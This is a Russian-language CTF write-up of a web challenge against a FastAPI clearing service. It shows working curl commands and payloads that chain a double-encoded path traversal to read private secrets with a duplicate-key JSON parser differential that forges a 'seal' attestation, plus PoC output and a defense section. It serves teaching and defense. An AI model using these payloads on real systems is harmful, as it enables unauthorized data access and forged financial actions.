# Доверяй, но сверяй

| | |
|---|---|
| **Платформа / Событие** | cybersec-in-fintech-2026 |
| **Категория** | web |
| **Сложность** | medium |
| **Статус** | done |
| **Дата решения** | 04.12.2026 |
| **Ссылка на таск** | NOURL|

## TL;DR

Два бага в одном сервисе (FastAPI, клиринговая платформа КОНТУР, `source.zip` прилагается к заданию):

1. `/api/v1/exports/download`: проверки пути выполняются между двумя URL-декодировками. Двойное кодирование `%252e%252e` проходит regex и проверку на `..`, после `unquote()` превращается в `..` — чтение произвольных `.json` внутри `DATA_ROOT`. Читаем приватный `settlement-window.json` с секретными `protected_case_ref` и `authorization_receipt`.
2. `/api/v1/attestations/dispatch`: тело парсится дважды с разными правилами разрешения дубликатов ключей JSON — проверка подписи и авторизация идут по первому вхождению, исполнение по последнему. Подписываем сервером легитимную `inspect`-аттестацию, а исполняется подставленная `seal`-копия.

**Флаг:** `CTF365{tw0_p4rs3rs_0n3_s1gn4tur3}`

Цепочка в одной строке: `auth/guest` -> `exports/download?path=reports/%252e%252e/%252e%252e/private/settlement-window.json` -> секреты -> `attestations/draft` (HMAC на inspect) -> `dispatch` с двумя ключами `attestation` -> `settlement_sealed` -> `control_marker`.

## Recon

Дан стенд `http://89.108.127.99:8100` и архив `source.zip`. `/docs`, `/redoc` и `/openapi.json` выключены (`docs_url=None` в `__init__.py`), поэтому поверхность API собираем из исходников и `static/console.js`.

![recon.png](recon.png)

Структура исходников:

```text
app/
  __init__.py        # FastAPI, SessionMiddleware (ключ генерится на старте), FLAG в app.state
  persistence.py     # данные: private/settlement-window.json (0600), ключ HMAC (0600), публичные отчеты
  routes/api.py      # все эндпоинты /api/v1 — здесь оба бага
  security.py        # HMAC-подпись, parse_auth_record, eligible()
  settings.py        # константы стенда
  static/console.js  # как фронт дергает API
wsgi.py
```

![fig1.png](fig1.png)

Из `settings.py` — что статично и не меняется от рестарта к рестарту:

```python
DATA_ROOT    = Path(os.getenv("CLEARING_DATA_ROOT", "/srv/clearing-data")).resolve()
EXPORT_ROOT  = DATA_ROOT / "public"                              # каталог легальных выгрузок
CONTEXT_FILE = DATA_ROOT / "private" / "settlement-window.json"  # chmod 0600, секреты

PUBLIC_CASE    = "RCL-2610-0042-REVIEW"
PUBLIC_RECEIPT = "OBS-2610-042"
SUBJECT        = "analyst:shift-a"
WINDOW         = "2026-10-16"
```

Из `persistence.py` — что динамично, генерится `secrets.token_hex` на старте инстанса:

```python
"protected_case_ref":    "RCL-2610-0042-" + secrets.token_hex(6).upper(),
"authorization_receipt": "ARC-"           + secrets.token_hex(12).upper(),
```

Оба значения лежат в `CONTEXT_FILE` с правами 0600 и наружу не отдаются ни одним эндпоинтом: в `/reconciliations` подставлены только публичные `PUBLIC_CASE`/`PUBLIC_RECEIPT`. Флаг живет в `env FLAG` и выдается ровно в одном месте — в ветке `scope == "seal"` обработчика `dispatch`. Значит, для решения не хватает двух примитивов: чтения файлов (есть эндпоинт `download`) и обхода логики подписи (`dispatch` парсит тело дважды). Оба видны из кода сразу.

## Steps

### 1. Гостевая сессия

Все эндпоинты, кроме `auth/guest`, начинаются с проверки `request.session.get("subject") == SUBJECT` — сначала логинимся гостем, cookie складываем в jar:

```bash
$ BASE=http://89.108.127.99:8100
$ curl -s -c cookies.txt -X POST $BASE/api/v1/auth/guest
{"subject":"analyst:shift-a","role":"shift_analyst","display_name":"Дежурный аналитик"}
```

Сессия — подписанная cookie (SessionMiddleware), разбирать ее не нужно, curl сам хранит. Если инстанс перезагрузился — просто повтори этот шаг.

### 2. Читаем приватный контекст через exports/download

![fig2.png](fig2.png)

Код эндпоинта (`routes/api.py`):

```python
EXPORT_PATTERN = re.compile(r"reports/[A-Za-z0-9%_./-]+\.json\Z")

path = request.query_params.get("path", "")
if len(path) > 512 or not EXPORT_PATTERN.fullmatch(path):      # (1) regex: % и . входят в класс
    return bad("invalid_export_path")
if any(part in (".", "..") for part in Path(path).parts):      # (2) проверка на '..'
    return bad("invalid_export_path")

resource = (EXPORT_ROOT / unquote(path)).resolve()             # (3) вторая декодировка + нормализация
if not resource.is_relative_to(DATA_ROOT):                     # (4) scope: весь DATA_ROOT
    return bad("export_scope_violation", 403)
if not resource.is_file():
    return bad("export_not_found", 404)
```

Порядок операций — уязвимость validate-before-normalize:

- Starlette при разборе query string уже декодировала `%XX` один раз. На шаге (2) `%252e%252e` выглядит как `%2e%2e` — это еще не `..`, проверка проходит. На шаге (1) `%` легально входит в класс символов regex.
- Шаг (3) декодирует второй раз: `%2e%2e` становится `..`, и `resolve()` нормализует путь.
- Шаг (4) ограничивает `DATA_ROOT` целиком, а не каталог выгрузок. Приватный файл лежит именно внутри `DATA_ROOT`, поэтому проверка проходит.

Математика путей — почему нужны ДВА `%2e%2e`:

> `EXPORT_ROOT` = `DATA_ROOT/public`, путь строится как `EXPORT_ROOT / path`.
> Один `%2e%2e` (`reports/../private/...`) дает `public/reports/../private` = `public/private` — такого каталога нет.
> Первый прогон я сделал именно так и получил честный `{"error":"export_not_found"}`: все проверки пройдены, файла просто нет по этому пути. Отсюда вывод: подниматься надо на два уровня — `reports/../../private/...` = `DATA_ROOT/private/...`.

Проверка понимания декодировок — одиночное кодирование действительно режется шагом (2):

```bash
$ curl -s -b cookies.txt "$BASE/api/v1/exports/download?path=reports/%2e%2e/private/settlement-window.json"
{"error":"invalid_export_path"}
```

Двойное кодирование и два уровня подъема:

```bash
$ curl -s -b cookies.txt "$BASE/api/v1/exports/download?path=reports/%252e%252e/%252e%252e/private/settlement-window.json"
{
  "window": "2026-10-16",
  "protected_case_ref": "RCL-2610-0042-E41C091A34D1",
  "authorization_receipt": "ARC-315505E1118E44EAF4383FD4",
  "reason": "unposted net position in external settlement window",
  "status": "pending_controller_attestation"
}
```


Секреты на руках. Значения динамические: при перезапуске стенда станут другими, поэтому шаги 2 и 3 всегда выполняем заново на актуальном инстансе.

Про ограничения примитива: regex требует суффикс `.json`, так что читаются только JSON-файлы внутри `DATA_ROOT`. Ключ подписи (`/srv/clearing-keys/dispatch.key`) — не JSON и лежит выше `DATA_ROOT`, не читается. Он и не нужен.

### 3. Получаем подпись для inspect-аттестации

Эндпоинт `draft` подписывает любую запись, на которую у subject есть право `inspect`. Из `security.py`:

```python
def eligible(subject, case_ref, scope):
    access = {
        SUBJECT:                 {"cases": [PUBLIC_CASE], "scopes": ["inspect"]},
        "controller:settlement": {"cases": ["*"],         "scopes": ["inspect", "seal"]},
    }
```

Наш subject — `analyst:shift-a`: право `inspect` на `PUBLIC_CASE`. Оба значения публичные, берем из `settings.py`. Поле `receipt_ref` должно попасть под `RECEIPT_PATTERN = re.compile(r"[A-Z0-9-]{8,48}\Z")` — `OBS-2610-042` проходит:

```bash
$ curl -s -b cookies.txt -X POST $BASE/api/v1/attestations/draft \
    -H 'Content-Type: application/json' \
    -d '{"case_ref":"RCL-2610-0042-REVIEW","receipt_ref":"OBS-2610-042"}'
{
  "attestation": {
    "window": "2026-10-16",
    "subject": "analyst:shift-a",
    "case_ref": "RCL-2610-0042-REVIEW",
    "receipt_ref": "OBS-2610-042",
    "scope": "inspect"
  },
  "signature": "ae6ba6964c60da0be70ffa209551073beb2aec85a3a86ff0ca23eee7a899a8aa",
  "signing_profile": "dispatch-v3"
}
```

Подпись — HMAC-SHA256 от канонической сериализации записи (`sort_keys=True`, компактные разделители, `ensure_ascii=False`). Ключ подписи мы не знаем и не узнаем — он не нужен: подпись валидна ровно для этой inspect-записи, и мы переиспользуем ее как есть.

### 4. dispatch: два парсера, одна подпись

Обработчик `dispatch` разбирает одно и то же тело дважды (`routes/api.py` + `security.py`):

```python
def parse_auth_record(payload: bytes):
    def merge_pairs(pairs):
        return dict(reversed(pairs))       # при дублях побеждает ПЕРВОЕ вхождение
    return json.loads(payload, object_pairs_hook=merge_pairs)
```

```python
verified_body = parse_auth_record(data)            # парсер N1
verified, signature = verified_body["attestation"], verified_body["signature"]
# ...
if not verify_record(verified, signature):         # HMAC по канонической сериализации
    return bad("signature_invalid", 403)
if (verified.get("subject") != request.session["subject"]
        or verified.get("window") != WINDOW):
    return bad("attestation_context_mismatch", 403)
if not eligible(..., verified.get("case_ref"), verified.get("scope")):
    return bad("attestation_forbidden", 403)

dispatch = json.loads(data)                        # парсер N2: стандартный, при дублях ПОСЛЕДНЕЕ
effective = dispatch["attestation"]
# ...
```

Дальше dispatch читает только `effective` — а это уже другой объект:

- `scope == "inspect"` — просто "принято", легальное поведение консоли;
- `scope == "seal"` — сверка `case_ref`/`receipt_ref` с секретами приватного контекста и выдача `control_marker` (флага).

Авторизация (`eligible`) выполнена над verified-копией. Значит, если в теле положить два ключа `attestation`, проверяется первый (подписанный inspect), а исполняется второй (seal с украденными на шаге 2 секретами). Проверки равенства на effective идут против значений, которые у нас уже есть.

Собираем `payload.json`. Первая копия `attestation` — дословно объект из ответа `draft` (порядок полей не важен: сервер сам канонизирует перед HMAC; важно не менять состав полей и значения, иначе подпись разойдется). Вторая копия — seal с секретами из шага 2:

```json
{"attestation":{"window":"2026-10-16","subject":"analyst:shift-a","case_ref":"RCL-2610-0042-REVIEW","receipt_ref":"OBS-2610-042","scope":"inspect"},"signature":"ae6ba6964c60da0be70ffa209551073beb2aec85a3a86ff0ca23eee7a899a8aa","attestation":{"window":"2026-10-16","subject":"analyst:shift-a","case_ref":"RCL-2610-0042-E41C091A34D1","receipt_ref":"ARC-315505E1118E44EAF4383FD4","scope":"seal"}}
```

После рестарта стенда меняются ровно три вещи: `case_ref` и `receipt_ref` во второй копии (из шага 2) и `signature` (из шага 3). Остальное — константы. Поля `subject`/`window` во второй копии не проверяются, оставлены для симметрии.

```bash
$ curl -s -b cookies.txt -X POST $BASE/api/v1/attestations/dispatch \
    -H 'Content-Type: application/json' \
    --data-binary @payload.json
{
  "result": "settlement_sealed",
  "case_ref": "RCL-2610-0042-E41C091A34D1",
  "control_marker": "CTF365{tw0_p4rs3rs_0n3_s1gn4tur3}",
  "window": "2026-10-16"
}
```

Флаг: `CTF365{tw0_p4rs3rs_0n3_s1gn4tur3}`

### 5. Чистим за собой

Чистить нечего: файлов на сервер не загружали, состояние не меняли (seal-ветка dispatch только читает контекст), cookie сессии умрет вместе с инстансом. Если нужно сбросить сессию руками — повторный POST на `auth/guest` делает `session.clear()` и выдает новую.

Вся цепочка автоматизирована: `python3 exploit.py` (см. Artifacts).

## Why it works

Ментальная модель: чему именно приложение доверяло и почему обе его защиты не сработали.

**1. Download доверял строке между двумя декодировками.** Валидация (regex и запрет `..` в parts) выполнена над значением, которое потом еще раз декодируется и нормализуется. Это CWE-22/23 в связке с CWE-180 (неверный порядок операций: сначала проверка, потом нормализация). Обход прямой: закодировать payload так, чтобы в момент проверки он выглядел безобидно (`%2e%2e`), а в момент исполнения был `..`.

**2. Scope-проверка была, но не к тому каталогу.** `is_relative_to(DATA_ROOT)` — контейнмент до корня данных, а не до каталога выгрузок. Разница в один уровень, и на этом уровне лежит весь `private/`. Плюс класс символов regex содержит `%` — то есть закодированный ввод разрешен в строку, которая потом проверяется. Это типовой источник обходов.

**3. Dispatch доверял, что два парсинга одного тела согласованы.** `parse_auth_record` (первые дубликаты) и `json.loads` (последние дубликаты) возвращают разные объекты из одних и тех же байт. Верифицируется один, исполняется другой — класс CWE-436 (interpretation conflict / parser differential). Название таска — прямая подсказка: "доверяй" (verified) и "сверяй" (effective) здесь оказались двумя разными объектами.

**4. Подпись привязана к dict, а не к исполнению.** `verify_record` сериализует dict канонически и сверяет HMAC. Это корректно, пока объект, который проверили, и объект, который ушел в бизнес-логику, — один и тот же. Здесь их два, поэтому подпись честная, а действие — нет. Ключ подписи не понадобился вовсе: одной валидной подписи достаточно, если можно подменить, к какой копии она относится.

**5. Почему medium.** Каждый шаг по отдельности простой, но цепочку надо собрать: заметить `unquote()` после проверок, правильно посчитать уровни (`EXPORT_ROOT` — это `public`, нужен подъем на два), увидеть хук `dict(reversed(pairs))` и понять, что `draft` — оракул подписи для произвольных разрешенных записей. Любая одна нормальная проверка в любом звене разорвала бы цепочку.

## Defense

Конкретные механизмы, а не "валидировать ввод".

1. **Один парсинг на запрос.** Тело `dispatch` разобрать один раз, этот же объект использовать и для верификации, и для исполнения. Дубликаты ключей запрещать на уровне парсера:

```python
def reject_duplicates(pairs):
    seen = set()
    for key, _ in pairs:
        if key in seen:
            raise ValueError("duplicate key: " + key)
        seen.add(key)
    return dict(pairs)
```

`json.loads(body, object_pairs_hook=reject_duplicates)` — и нотация с двумя `attestation` становится невозможной физически. Заодно: авторизация должна проверять тот же объект, который исполняется.

2. **Порядок работы с путем: сначала декодирование и нормализация, потом проверки.** Схема: не пропускать `%` в сыром вводе (или декодировать самим и проверять уже декодированное), затем `Path.resolve()`, затем сравнение с самой узкой базой — `EXPORT_ROOT / "reports"`, а не `DATA_ROOT`. Еще лучше: пути не принимать вообще, выдавать файлы по идентификатору из whitelist.

3. **Роль для seal.** Право `scope=seal` есть только у `controller:settlement`, которого у гостевой сессии нет и быть не должно. Seal — выпуск финансового контрольного документа; ему место за отдельной ролью, подтвержденной вне этого же запроса.

4. **Секреты — из корня данных приложения.** Даже при 0600 файл читается любым примитивом чтения внутри `DATA_ROOT` (здесь таким примитивом стал `download`). ENV или secret manager, ротация после инцидента. `protected_case_ref` и `authorization_receipt` работают как пароль — сверка на равенство, а пароли не должны лежать в читаемом каталоге.

5. **Детекция (вторая линия).** Логировать сырые тела `dispatch` и алертить на повторяющиеся ключи JSON; алерт на `%` и `..` в параметре `path`; логировать resolved-путь запросов к `download`, вышедших за пределы `reports/`.

## Artifacts

- `exploit.py` — PoC: вся цепочка одной командой (`pip install requests; python3 exploit.py`), секреты и подпись берет сам на текущем инстансе
- `EXPLANATION.md` — теория по классам: path traversal, validate-before-normalize, parser differential
- `recon.png`, `fig1.png`-`fig5.png` — скриншоты (что снимать — ниже)

Вывод прогона PoC:

```console
$ python3 exploit.py

=== [1] auth/guest ===
200 {"subject":"analyst:shift-a","role":"shift_analyst","display_name":"Дежурный аналитик"}

=== [2] exports/download path traversal (double-encoded dots) ===
200 {"window": "2026-10-16", "protected_case_ref": "RCL-2610-0042-E41C091A34D1",
     "authorization_receipt": "ARC-315505E1118E44EAF4383FD4", ...}
[*] protected_case_ref    = RCL-2610-0042-E41C091A34D1
[*] authorization_receipt = ARC-315505E1118E44EAF4383FD4

=== [3] attestations/draft (sign legit inspect record) ===
200 {..., "signature": "ae6ba6964c60da0be70ffa209551073beb2aec85a3a86ff0ca23eee7a899a8aa", ...}
[*] signature = ae6ba6964c60da0be70ffa209551073beb2aec85a3a86ff0ca23eee7a899a8aa

=== [4] attestations/dispatch (duplicate-key confusion) ===
200 {"result":"settlement_sealed","case_ref":"RCL-2610-0042-E41C091A34D1",
     "control_marker":"CTF365{tw0_p4rs3rs_0n3_s1gn4tur3}","window":"2026-10-16"}

[+] FLAG: CTF365{tw0_p4rs3rs_0n3_s1gn4tur3}
```

## Скриншоты (что и где снимать)

- `recon.png` — главная страница стенда `http://89.108.127.99:8100`: консоль КОНТУР, легенда про расчетный цикл, форма аттестации, список выгрузок. Снять до любых запросов.
- `fig1.png` — распакованный `source.zip` в редакторе: дерево `app/` и открытый `settings.py` с константами (`PUBLIC_CASE`, `PUBLIC_RECEIPT`, `SUBJECT`, `WINDOW`, пути `DATA_ROOT`/`CONTEXT_FILE`).

## References

- [PortSwigger: File path traversal](https://portswigger.net/web-security/file-path-traversal) — методика traversal и обходы фильтров кодированием
- [PortSwigger: Obfuscating attacks using encodings](https://portswigger.net/web-security/essential-skills/obfuscating-attacks-using-encodings) — двойное кодирование и проверки на нормализованных данных
- [OWASP: Path Traversal](https://owasp.org/www-community/attacks/Path_Traversal)
- [Bishop Fox: An Exploration of JSON Interoperability Vulnerabilities](https://bishopfox.com/blog/json-interoperability-vulnerabilities) — парсер-дифференциалы и дубликаты ключей
- [CWE-22](https://cwe.mitre.org/data/definitions/22.html) / [CWE-23](https://cwe.mitre.org/data/definitions/23.html) — path traversal
- [CWE-180](https://cwe.mitre.org/data/definitions/180.html) — incorrect order of operations (проверка до нормализации)
- [CWE-436](https://cwe.mitre.org/data/definitions/436.html) — interpretation conflict (parser differential)
- [CWE-345](https://cwe.mitre.org/data/definitions/345.html) — insufficient verification of data authenticity
